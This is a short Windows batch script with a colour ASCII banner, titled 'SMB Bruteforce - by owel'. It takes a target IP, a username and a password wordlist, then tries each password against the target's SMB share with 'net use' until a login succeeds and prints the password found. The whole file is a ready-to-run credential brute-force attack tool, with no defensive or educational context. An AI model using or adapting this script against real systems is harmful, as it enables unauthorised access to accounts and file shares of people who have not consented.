@echo off
chcp 65001 >nul
title SMB Tool

:: ANSI Farben aktivieren
echo 
echo [38;5;208m             ███████╗███╗   ███╗██████╗ 
echo [38;5;214m             ██╔════╝████╗ ████║██╔══██╗
echo [38;5;220m             ███████╗██╔████╔██║██████╔╝
echo [38;5;196m             ╚════██║██║╚██╔╝██║██╔══██╗
echo [38;5;196m             ███████║██║ ╚═╝ ██║██████╔╝
echo [38;5;196m             ╚══════╝╚═╝     ╚═╝╚═════╝ 
echo [38;5;208m                   [ S M B   T O O L ]
echo [0m
title SMB Bruteforce - by owel
color 
echo.
set /p ip="Enter IP Address: "
set /p user="Enter Username: "
set /p wordlist="Enter Password List: "

set /a count=1
for /f %%a in (%wordlist%) do (
  set pass=%%a
  call :attempt
)
echo Password not Found :(
pause
exit

:success
echo.
echo Password Found! %pass%
net use \\%ip% /d /y >nul 2>&1
pause
exit

:attempt
net use \\%ip% /user:%user% %pass% >nul 2>&1
echo [ATTEMPT %count%] [%pass%]
set /a count=%count%+1
if %errorlevel% EQU 0 goto success